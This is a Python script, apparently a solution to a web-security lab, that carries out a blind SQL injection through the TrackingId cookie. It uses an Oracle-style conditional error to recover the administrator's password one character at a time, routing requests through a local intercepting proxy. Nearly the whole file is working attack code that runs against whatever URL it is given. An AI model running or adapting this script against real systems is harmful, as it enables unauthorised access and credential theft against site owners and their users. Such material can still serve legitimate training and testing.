import requests
import sys
import urllib3
import urllib.parse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}

def sqli_password(url):
    password_extracted = ""
    for i in range(1, 21):
        for j in range(32, 126):
            sqli_payload = "' || (select CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users where username='administrator' and ascii(substr(password, %s, 1))='%s') || '" % (i, j)
            sqli_payload_encoded = urllib.parse.quote(sqli_payload)
            cookie = {'TrackingId' : 'your_tracking_id' + sqli_payload_encoded, 'session' : 'your_session_id'}
            r = requests.get(url, cookies=cookie, verify=False, proxies=proxies)
            if r.status_code == 500:
                password_extracted += chr(j)
                sys.stdout.write('\r' + password_extracted)
                sys.stdout.flush()
                break
            else:
                sys.stdout.write('\r' + password_extracted + chr(j))
                sys.stdout.flush()
                
def main():
    if len(sys.argv) != 2:
        print("(+) Usage: %s <url>" % sys.argv[0])
        print("(+) Example: %s http://example.com/login" % sys.argv[0])

    url = sys.argv[1]
    print("(+) Retrieving administrator password...")
    sqli_password(url)


if __name__ == "__main__":
    main()